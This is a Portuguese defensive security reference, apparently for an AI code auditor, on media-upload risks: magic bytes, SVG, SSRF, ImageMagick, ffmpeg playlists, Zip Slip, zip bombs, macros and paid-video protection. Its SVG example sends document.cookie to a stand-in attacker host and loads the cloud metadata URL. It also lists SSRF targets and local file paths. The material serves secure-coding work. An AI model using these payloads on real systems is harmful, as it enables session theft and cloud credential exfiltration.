# Processamento de mídia e upload (imagem, vídeo, SVG, arquivos compactados, Office/PDF, SSRF, proteção de vídeo de curso pago)

> Consultado por: auditor-interface. Fonte: estudo-base 05 + OWASP File Upload Cheat Sheet, OWASP SSRF Prevention Cheat Sheet, ImageMagick Security Policy, CVE-2016-3714 (ImageTragick), ffmpeg security advisories, libvips docs, EFF (privacidade de EXIF).
>
> Validação de upload por magic bytes já está detalhada em `references/ai-vibe-coding.md`, **ITEM 17** (por que, código). Aqui só se referencia; não duplicar. **Este arquivo é a fonte do conteúdo de UPLOAD em profundidade** (tipo real, imagem, vídeo, arquivos compactados, Office/PDF, SVG); `references/storage-objetos.md` cobre só bucket/presigned/ACL e aponta para cá.
>
> **Severidade canônica (idêntica em `storage-objetos.md`):** Upload sem conferir o tipo real (magic bytes): **ALTO, CRÍTICO quando o arquivo é servido na mesma origem ou executado**.

## Princípio operacional

**Processar mídia enviada por usuário é execução remota de código por padrão, se não houver precaução.** ImageMagick teve vulnerabilidade categórica (ImageTragick, CVE-2016-3714) que executava comandos embutidos em arquivos de imagem; ffmpeg pode buscar URLs internas via playlists HLS (SSRF). Um polyglot (arquivo que é imagem válida e também HTML/JS) vira XSS se servido com tipo errado. EXIF vaza GPS. Regra: validar o tipo real, limitar tamanho e dimensões, re-encodar em worker isolado, stripar metadados e servir de domínio separado com `nosniff`.

## O que procurar no código

- Upload: rotas com `multipart/form-data`, `multer`, `formidable`, `busboy`, `UploadFile` (FastAPI), presigned URLs (`getSignedUrl`, `createPresignedPost`), `supabase.storage.upload`
- Processamento: `sharp`, `jimp`, `gm`, `imagemagick`, `child_process.exec('convert ...')`, `fluent-ffmpeg`, `ffmpeg`, `pdf-lib`, `pdf2pic`, `libvips`
- Tipo: `file-type`, `python-magic`, `mimemagic` (bom) vs `file.mimetype`, `originalname.endsWith` (ruim)
- Fetch de URL do usuário: `fetch(req.body.url)`, `axios.get(imageUrl)`, "importar imagem por link", avatar por URL, preview de link

```bash
grep -rnE "originalname|\.endsWith\(['\"]\.(png|jpe?g|gif|svg)" .
grep -rnE "file\.mimetype|req\.file\.type|content_type ==" .
grep -rnE "file-type|fileTypeFromBuffer|python-magic|magic\.from_buffer" .   # ausência = achado
grep -rnE "limits:\s*\{|fileSize|MAX_CONTENT_LENGTH|client_max_body_size" .
grep -rnE "limitInputPixels|max_pixels|MAX_IMAGE_PIXELS" .
grep -rnE "image/svg\+xml|\.svg" .
grep -rnE "DOMPurify|svg-sanitizer|sanitize-svg" .
grep -rnE "policy\.xml" . ; grep -rnE "exec\(.*(convert|magick|ffmpeg)" .
grep -rnE "protocol_whitelist" .
grep -rnE "fetch\((req\.|body\.|params\.|query\.)|axios\.get\((req\.|url)" .
grep -rnE "X-Content-Type-Options|nosniff" .
grep -rnE "withMetadata\(|-strip|exiftool" .
```

## Checks com severidade

| Check | Severidade |
|---|---|
| Upload sem conferir o tipo real (magic bytes) — só extensão ou `Content-Type` do cliente; ver `ai-vibe-coding.md` ITEM 17 | **ALTO, CRÍTICO quando o arquivo é servido na mesma origem ou executado** |
| Bucket/rota servindo upload direto com `Content-Type` vindo do usuário (HTML/SVG upload vira XSS) | ALTO |
| SVG aceito sem sanitização ou servido na mesma origem do app | ALTO (XSS; SSRF se rasterizado no servidor) |
| SSRF por URL de imagem: servidor baixa URL fornecida pelo usuário sem allowlist/bloqueio de IP interno | ALTO (CRÍTICO se alcança metadata da nuvem) |
| ImageMagick com `policy.xml` padrão (coders perigosos habilitados) ou versão pré-correção do ImageTragick | ALTO |
| ffmpeg processando input do usuário **sem forçar o formato de entrada (`-f`)** e/ou com `file` na `-protocol_whitelist` (playlist HLS/`concat` lê arquivo local do servidor) e sem sandbox | ALTO (CRÍTICO se o worker tem segredos/credenciais no mesmo sistema de arquivos) |
| Extração de arquivo compactado (zip/tar/rar/7z) sem validar o caminho de cada entrada (**Zip Slip**) | CRÍTICO (sobrescrita de arquivo no servidor → execução de código) |
| Extração sem limite de tamanho total/nº de arquivos/razão de compressão (**zip bomb**) | ALTO (DoS: disco/CPU/memória) |
| Upload de Office/PDF aceito e servido/aberto por outros usuários sem varredura/desarmamento (macros, JavaScript/ações de lançamento em PDF, arquivos embutidos) | ALTO |
| Vídeo de curso pago no player com URL direta/permanente do arquivo (`.mp4`/`.m3u8` público, sem assinatura/expiração e sem restrição de domínio) | ALTO (vaza o produto inteiro; cruza com `pagamentos.md`) |
| Vídeo de curso "não listado" do YouTube tratado como privado | ALTO |
| Sem limite de tamanho de arquivo | ALTO (DoS por disco cheio) |
| Sem limite de resolução/pixels | ALTO (decompression bomb) |
| Nome original do arquivo usado no caminho de storage (`../../`) | ALTO (path traversal) |
| EXIF/GPS não removido | MÉDIO em SaaS de foto / perfil público |
| Sem antivírus em upload público de documentos | MÉDIO (depende do contexto) |
| Conversão de vídeo/imagem pesada dentro do request síncrono | MÉDIO (deveria ser job em fila) |
| Sem timeout duro de processamento / retry infinito na fila | MÉDIO |
| Sem CSP `img-src`/`media-src` restritiva | BAIXO |

## SVG com script

SVG é XML executável. Este arquivo "é uma imagem":
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://atacante.com/?c='+document.cookie)">
  <script>alert(document.domain)</script>
  <image href="http://169.254.169.254/latest/meta-data/" />
</svg>
```
- Aberto direto no navegador na mesma origem do app → executa JavaScript com a sessão do usuário (XSS armazenado).
- Rasterizado no servidor (ImageMagick/librsvg) → `href` externo pode fazer o servidor buscar URL interna (SSRF).

**Defesa:** rejeitar SVG se não for essencial; se for, sanitizar (DOMPurify com perfil SVG, `svg-sanitizer`), converter para PNG em worker sem rede, e servir de domínio separado (`usercontent.dominio.com`) com `Content-Disposition: attachment` ou `Content-Security-Policy: script-src 'none'`.

## SSRF por URL de imagem

Funcionalidades "colar link da imagem", "avatar por URL", "gerar preview do link", webhook com imagem: o servidor faz a requisição. O atacante manda `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (credenciais da nuvem), `http://localhost:6379`, `http://10.0.0.5/admin`, ou um domínio que resolve para IP interno (DNS rebinding).

**Defesa:** só `https`; resolver o DNS e bloquear IPs privados, loopback, link-local (`169.254.0.0/16`), `::1`, `fc00::/7` **no IP já resolvido** (e na conexão efetiva, não só antes); não seguir redirects (ou revalidar cada um); timeout e tamanho máximo; worker com egress restrito (ver `infra-rede.md`, IMDSv2).

## Padrão correto

```ts
import { fileTypeFromBuffer } from "file-type";   // detalhe em ai-vibe-coding.md ITEM 17
import sharp from "sharp";
import { randomUUID } from "crypto";

const MAX_BYTES = 5 * 1024 * 1024;
const TIPOS = new Set(["image/jpeg", "image/png", "image/webp"]); // SVG fora

if (buffer.length > MAX_BYTES) throw new Error("Arquivo grande demais");
const tipo = await fileTypeFromBuffer(buffer);
if (!tipo || !TIPOS.has(tipo.mime)) throw new Error("Tipo não permitido");

const saida = await sharp(buffer, { limitInputPixels: 40_000_000 }) // anti pixel bomb
  .rotate()                     // aplica orientação; sharp não copia EXIF por padrão
  .resize(2048, 2048, { fit: "inside" })
  .webp({ quality: 85 })        // re-encode: elimina polyglot
  .toBuffer();

await storage.put(`usuarios/${usuarioId}/${randomUUID()}.webp`, saida, {
  contentType: "image/webp",    // definido pelo servidor, nunca pelo cliente
});
// Servir de usercontent.dominio.com com X-Content-Type-Options: nosniff
```

ImageMagick, se inevitável: `policy.xml` desabilitando coders `MSL, URL, EPHEMERAL, MVG, HTTPS, HTTP, FTP, TEXT, SHOW, WIN, PLT, LABEL, PS, PS2, PS3, EPS, PDF, XPS`, versão atualizada, sem root. Preferir libvips/sharp. ffmpeg: ver seção "ffmpeg com arquivo de usuário (recomendação mais segura)" abaixo — **não** use `-protocol_whitelist file,crypto,data`, porque `file` continua permitindo ler arquivos locais por dentro de playlists.

## ffmpeg com arquivo de usuário (recomendação mais segura)

**Por que o `file` na whitelist é um furo:** o ffmpeg, por padrão, aceita **todos** os protocolos e só restringe os "aninhados" a um subconjunto por protocolo; a opção `-protocol_whitelist` define a lista permitida (prefixo `-` desativa) (fonte oficial conferida em 2026-12-12: https://ffmpeg.org/ffmpeg-protocols.html). Se o ffmpeg abre uma playlist HLS (`.m3u8`) enviada pelo atacante **lendo-a pelo protocolo `file`**, o conteúdo da playlist pode apontar para outros caminhos locais (`file:///etc/passwd`) e o `file` — que você liberou — os lê. Esse tipo de leitura local/SSRF via playlist é histórico (ex.: CVE-2016-1897 e CVE-2016-1898, listados em https://ffmpeg.org/security.html; a página lista as correções, a descrição detalhada está no NVD `[conferir]`). Whitelist com `file,crypto,data` **não resolve**: `crypto` e `data` só ajudam HLS criptografado/embutido, e o `file` é o problema.

**Recomendação (em camadas, da mais forte para a mais fraca; use todas que couberem):**

1. **Não aceite formatos que referenciam outros recursos** (HLS `.m3u8`, DASH `.mpd`, `concat`/ffconcat, legendas externas). Valide o tipo real por magic bytes (ITEM 17) e aceite só `mp4`/`mov`/`webm`/`mkv` etc. de uma lista fechada.
2. **Force o demuxer de entrada com `-f`** de acordo com o tipo validado — o ffmpeg deixa de "adivinhar" e nunca abre o demuxer de HLS/concat. A doc oficial: "`-f fmt` (input/output): força o formato; normalmente é detectado automaticamente" (https://ffmpeg.org/ffmpeg.html). Ex.: `-f mov,mp4,m4a,3gp,3g2,mj2` para MP4, `-f matroska,webm` para WebM.
3. **Reduza os protocolos ao mínimo:** entrada por **stdin** com `-protocol_whitelist pipe -i pipe:0` (o protocolo `pipe` lê de um descritor — `pipe:0` é o stdin — https://ffmpeg.org/ffmpeg-protocols.html#pipe), **sem `file`, sem `http`, sem `https`, sem `tcp`**. Limite: via pipe o ffmpeg não consegue "voltar" no arquivo; MP4 com o índice (`moov`) no fim pode falhar — nesse caso, passe o caminho do arquivo temporário **mas ainda com `-f` forçado e `-protocol_whitelist file`** (somente `file`, nada de `crypto,data`, nada de rede), dentro do sandbox do item 5.
4. **Build do ffmpeg sem o que não precisa:** a doc oficial permite compilar com `--disable-demuxer=hls` (e `--disable-demuxer=concat`, entre outros) e `--disable-protocols` + `--enable-protocol=pipe` (https://ffmpeg.org/ffmpeg-formats.html e https://ffmpeg.org/ffmpeg-protocols.html). Se não compila, use a lista de demuxers (`ffmpeg -demuxers`) para conferir o que está ativo.
5. **Sandbox é a garantia real** (as camadas acima reduzem superfície, não a eliminam): container sem rede (`--network none`), sistema de arquivos somente leitura, **só o arquivo de entrada montado** (sem `.env`, chaves, `~/.aws`), usuário sem privilégios, `seccomp` padrão, limites de CPU/memória/tempo (`timeout`), processamento em fila fora do request e saída em diretório de escrita separado. Com isso, mesmo um bypass lê apenas o arquivo do próprio atacante.
6. Opções do demuxer a manter nos padrões seguros: `enable_drefs` (MOV/MP4 externo) **desligado** (padrão; a doc avisa que ligar pode vazar informação), `use_absolute_path` **desligado** ("risco de segurança"), concat com `safe=1` (padrão) (https://ffmpeg.org/ffmpeg-formats.html). Se um dia precisar de HLS próprio: `allowed_extensions` restrito e `extension_picky` ligado (padrão), sempre com fonte confiável.

```bash
# MP4 validado por magic bytes → demuxer forçado, só pipe, sem rede, saída re-encodada
timeout 120 ffmpeg -nostdin -hide_banner -protocol_whitelist pipe -f mov,mp4,m4a,3gp,3g2,mj2 -i pipe:0 \
  -map 0:v:0 -map 0:a:0? -c:v libx264 -c:a aac -movflags +faststart -t 7200 /saida/video.mp4 < /entrada/arquivo_validado.mp4
# (rodar dentro de: docker run --rm --network none --read-only -v /entrada:/entrada:ro -v /saida:/saida ...)
```

## Arquivos compactados (zip/tar/rar/7z): Zip Slip e zip bomb

A OWASP File Upload Cheat Sheet **não recomenda aceitar ZIP** ("podem conter todo tipo de arquivo, e os vetores de ataque são numerosos") e manda calcular o limite de tamanho **depois** da descompressão, com métodos seguros (fonte oficial conferida em 2026-12-12: https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html). Se for indispensável (ex.: "enviar pacote de módulos"), trate dois ataques:

- **Zip Slip (path traversal na extração).** Uma entrada do arquivo chamada `../../app/server.js` ou `/etc/cron.d/x` é escrita **fora** da pasta de destino se o código junta o nome da entrada ao destino sem validar; resulta em sobrescrita de arquivo e, em geral, execução remota de código. Afeta zip, tar, jar, war, cpio, apk, rar e 7z (fonte oficial conferida em 2026-12-12: https://security.snyk.io/research/zip-slip-vulnerability). **Defesa:** para cada entrada, resolver o caminho final (`path.resolve(destino, entrada)`) e **recusar** se não começar com `destino + separador`; recusar caminhos absolutos, `..`, links simbólicos/hard links e nomes com bytes nulos; extrair para diretório temporário isolado, sem permissão de execução; ignorar o modo/dono do arquivo da entrada.
- **Zip bomb (decompression bomb).** Um ZIP pequeno que expande para gigabytes/terabytes; é a classe **CWE-409** ("manuseio impróprio de dados altamente comprimidos") e esgota CPU, memória e disco (fonte oficial conferida em 2026-12-12: https://cwe.mitre.org/data/definitions/409.html). **Defesa:** limites **duros durante a extração** (não confiar no tamanho declarado no cabeçalho): total de bytes (ex.: 200 MB), número de arquivos (ex.: 1 000), tamanho por arquivo, razão de compressão máxima (ex.: 100:1) e profundidade de aninhamento (**recusar zip dentro de zip**); abortar na primeira violação; extrair em worker com quota de disco, limite de memória e timeout.

```ts
// extração segura (esboço) — destino fixo, limites durante a leitura, sem ../, sem symlink
const RAIZ = path.resolve(tmpDir) + path.sep
let total = 0, arquivos = 0
for await (const entrada of abrirZip(buffer)) {                 // biblioteca que expõe entradas em stream
  if (++arquivos > 1000) throw new Error('arquivos demais')
  const alvo = path.resolve(RAIZ, entrada.nome)
  if (!alvo.startsWith(RAIZ) || entrada.ehLinkSimbolico) throw new Error('entrada fora do destino')   // Zip Slip
  for await (const pedaco of entrada.stream()) { total += pedaco.length; if (total > 200 * 1024 * 1024) throw new Error('arquivo grande demais depois de descompactar') }  // zip bomb
}
```

## Office e PDF enviados por usuário (macros e conteúdo ativo)

Extensão e magic bytes **não detectam conteúdo ativo**: `.docx/.xlsx` com macros VBA (ou os formatos `.docm/.xlsm`), `.doc/.xls` legados, links externos/OLE, e PDF com ações de JavaScript, "launch actions" e arquivos embutidos. A OWASP indica rodar o arquivo por **antivírus/sandbox** e por **CDR (Content Disarm & Reconstruct)** para PDF/DOCX etc. e cita que, em PDF, "o formato permite ações de JavaScript, ações de lançamento e arquivos embutidos (ISO 32000-1, seções 7.11.4 e 12.6.4); remova-os com CDR antes que outros usuários abram o arquivo" (https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html). Para infoproduto (material do aluno, comprovante, trabalho enviado, anexo no suporte): aceitar só o necessário (PDF/JPG/PNG), **recusar** formatos com macro (`.docm`, `.xlsm`, `.pptm`, `.xlsb`, `.doc`/`.xls`/`.ppt` binários legados), converter PDF → imagens/PDF "achatado" no servidor quando o destino é o suporte, nunca abrir upload de aluno no computador/Drive do seu time sem varredura, servir como download (`Content-Disposition: attachment`) de domínio separado, e usar antivírus (ex.: ClamAV) + CDR quando o arquivo será aberto por terceiros.

## Proteger o vídeo de curso pago (hotlink, URL assinada, domínio, DRM)

O vídeo é o produto. Se a URL do arquivo é pública e permanente, um aluno (ou um bot) copia o link e o produto inteiro vaza — e a proteção de bucket/URL assinada de `storage-objetos.md` vale aqui também. Princípios: (1) o **acesso ao vídeo é decidido pelo servidor** com base na matrícula paga (`pagamentos.md`/`webhooks.md`), (2) a **URL do stream expira** (assinada, curta, ligada ao usuário), (3) o player só toca em **domínios autorizados**, (4) sabendo que **nenhuma proteção impede gravação de tela** — o objetivo é tornar o vazamento caro e rastreável, não impossível.

| Controle | O que o fornecedor documenta (conferido em 2026-12-12) | Limite honesto |
|---|---|---|
| **URL assinada e com expiração** (CDN/bucket: S3/CloudFront/R2 presigned, HLS com segmentos assinados) | Presigned URL em R2: GET/HEAD/PUT/DELETE, expiração de 1 s a 7 dias e **não funciona em domínio customizado** (https://developers.cloudflare.com/r2/api/s3/presigned-urls/). Use TTL curto (minutos) e renove a URL a cada abertura de aula | Quem baixa dentro do TTL guarda o arquivo; assinatura sozinha não é DRM |
| **Restrição de domínio no player** (hotlink/embed) — **Vimeo** | "Privacidade de embed > **Domínios específicos**": até 50 domínios; outros sites recebem erro; subdomínios diretos incluídos; depende de plano; referrer policy estrita pode quebrar a verificação (https://help.vimeo.com/hc/en-us/articles/30030693052305-How-do-I-set-up-domain-level-privacy) | Baseia-se no cabeçalho `Referer` — quem baixa o arquivo/stream por fora ou falsifica o referer em ferramenta não-navegador pode contornar |
| **Restrição de domínio — Panda Video** | Recurso "domínios permitidos" no painel Segurança da conta; o aviso aparece quando a página de incorporação não está autorizada; **não funciona em apps/softwares locais** porque depende da política de referer do navegador (https://www.pandavideo.com/features/allowed-domains e https://help.pandavideo.com/en-us/category/security-jpphax) | Idem: é controle de navegador |
| **DRM / marca d'água dinâmica — Panda Video** | O fornecedor anuncia "DRM Watermark": marca d'água dinâmica renderizada dentro do vídeo para dificultar cópia, gravação e compartilhamento (https://www.pandavideo.com/drm/) | Marca d'água **identifica quem vazou** mas não impede a gravação de tela; o que "DRM" cobre exatamente (Widevine/FairPlay/PlayReady?) `[conferir na documentação oficial do Panda Video]` |
| **VTurb (Smart Player)** | Recurso "Anti-download" por vídeo, ativável no painel (Edit > Anti-download) para dificultar extensões e inspeção de código (https://help.vturb.com/en-us/article/131hdhd). Restrição por domínio/hotlink: `[conferir na documentação oficial da VTurb]` — não encontrei artigo oficial | "Dificultar", não impedir; VTurb é pensado para VSL/página de vendas, não necessariamente para área de membros |
| **YouTube "não listado"** | Não listado **não é privado**: "qualquer pessoa com o link pode ver e compartilhar"; só fica fora da aba de vídeos e da busca (https://support.google.com/youtube/answer/157177). **Privado** exige conta Google autorizada por e-mail | Não use YouTube não listado para conteúdo pago; o link vaza em segundos e vale para sempre |
| **DRM de verdade** (Widevine/FairPlay/PlayReady com licença por usuário) | Em plataformas de vídeo que oferecem (verificar o plano): conteúdo criptografado + licença emitida só para sessão autorizada | Mesmo assim, captura de tela/HDMI e câmera no monitor continuam possíveis; nível L3 do Widevine em navegador é mais fraco `[conferir na documentação oficial do fornecedor]` |

**Checklist de auditoria:** grep por `.mp4`/`.m3u8` públicos em HTML (`<video src=`, `<source src=`) de páginas de aluno; `Access-Control-Allow-Origin: *` no CDN de vídeo; URLs de vídeo sem `Expires`/`Signature`/`token`; ID do vídeo previsível (sequencial) sem checar matrícula; `iframe` do player sem restrição de domínio configurada no fornecedor; lista de domínios permitidos incluindo `*`, `localhost` ou domínios de teste em produção; webhook de reembolso/chargeback que **não** revoga a matrícula (acesso ao stream continua); links "pré-visualizar aula" que dão o vídeo completo.

## Antipadrões

- "A extensão é .jpg, então é imagem"
- Confiar em `Content-Type: image/jpeg` enviado pelo cliente
- ImageMagick com policy padrão, rodando como root
- `ffmpeg -i entrada_do_usuario.m3u8` / `-i arquivo_qualquer` deixando o ffmpeg adivinhar o formato (HLS e `concat` leem outros arquivos e URLs)
- `-protocol_whitelist file,crypto,data` achando que isso "protege" (o `file` é justamente o que lê `/etc/passwd` via playlist)
- Servir SVG de usuário como `image/svg+xml` na mesma origem do app
- Preservar nome original do arquivo no storage
- Processar vídeo de 100MB dentro da requisição HTTP
- Não remover EXIF de foto publicada (GPS de casa)
- `fetch(urlDoUsuario)` no servidor sem bloquear IP interno

## Como explicar ao usuário leigo

- **Magic bytes** [o "DNA" escondido no começo de todo arquivo, que diz o que ele realmente é]. Renomear `virus.exe` para `foto.jpg` muda o nome, não o DNA. Detalhe em `ai-vibe-coding.md` ITEM 17.
- **SVG com script** [uma "imagem" que na verdade é uma página com código dentro]. Como um cartão-postal com um gravador escondido que liga quando alguém olha.
- **SSRF** [convencer o seu servidor a ir buscar algo num lugar onde só ele tem acesso]. Como pedir ao funcionário "pega aquela foto no cofre da empresa e me mostra" — ele tem a chave, o golpista não.
- **Decompression bomb** [arquivo pequeno que, ao abrir, vira um gigante]. Como uma esponja comprimida que ocupa a sala inteira ao molhar e trava o servidor.
- **EXIF** [etiqueta invisível na foto com local exato, data e celular usado]. Publicar sem remover pode revelar o endereço da casa da pessoa.
- **Domínio separado para uploads** [guardar os pacotes de estranhos num galpão fora da loja], para que um pacote "explosivo" não afete a loja.
- **Zip Slip** [um arquivo .zip cujo conteúdo diz "guarde-me na pasta de baixo, por cima do arquivo importante do sistema"]. É o entregador que, em vez de deixar o pacote na recepção, entra e troca o cofre de lugar.
- **Zip bomb** [um .zip pequeno que, aberto, vira milhões de arquivos]. Como uma caixinha que, ao abrir, solta mil colchões infláveis e enche a sala inteira.
- **Macro em Office/PDF** [programinha escondido num documento "normal"]. É o envelope com carta bonita e, dentro, uma mola que dispara quando abre.
- **URL assinada com validade** [link de vídeo que vence em minutos, só para aquele aluno]. É a pulseira de show com hora marcada: copiar o link depois não adianta.
- **Restrição de domínio do player** [o vídeo só toca dentro do seu site]. Como um filme que só passa na sua sala de cinema; quem leva o endereço para outro site vê tela preta. Não impede alguém de gravar a tela — nada impede.

## Fontes

- OWASP File Upload Cheat Sheet; OWASP SSRF Prevention Cheat Sheet; OWASP guidance sobre SVG
- ImageMagick Security Policy (imagemagick.org/script/security-policy.php); NVD CVE-2016-3714 (ImageTragick)
- ffmpeg security advisories (https://ffmpeg.org/security.html) e documentação oficial: `protocol_whitelist` e protocolo `pipe` (https://ffmpeg.org/ffmpeg-protocols.html); `-f`, opções dos demuxers `hls`/`mov`/`concat` e `--disable-demuxer` (https://ffmpeg.org/ffmpeg-formats.html, https://ffmpeg.org/ffmpeg.html)
- OWASP File Upload Cheat Sheet (ZIP, CDR, conteúdo ativo em PDF); Snyk Zip Slip (https://security.snyk.io/research/zip-slip-vulnerability); CWE-409 (https://cwe.mitre.org/data/definitions/409.html)
- Vimeo Help — domain-level privacy; Panda Video — domínios permitidos e DRM Watermark; VTurb Help — anti-download; YouTube Help — configurações de privacidade (links na seção "Proteger o vídeo de curso pago"); Cloudflare R2 — presigned URLs
- libvips / sharp docs (`limitInputPixels`, metadados)
- EFF Surveillance Self-Defense (metadados de imagem)
- AWS EC2 docs — IMDSv2
- Estudo-base 05, domínio "Processamento de Mídia"
- `references/ai-vibe-coding.md` — ITEM 17
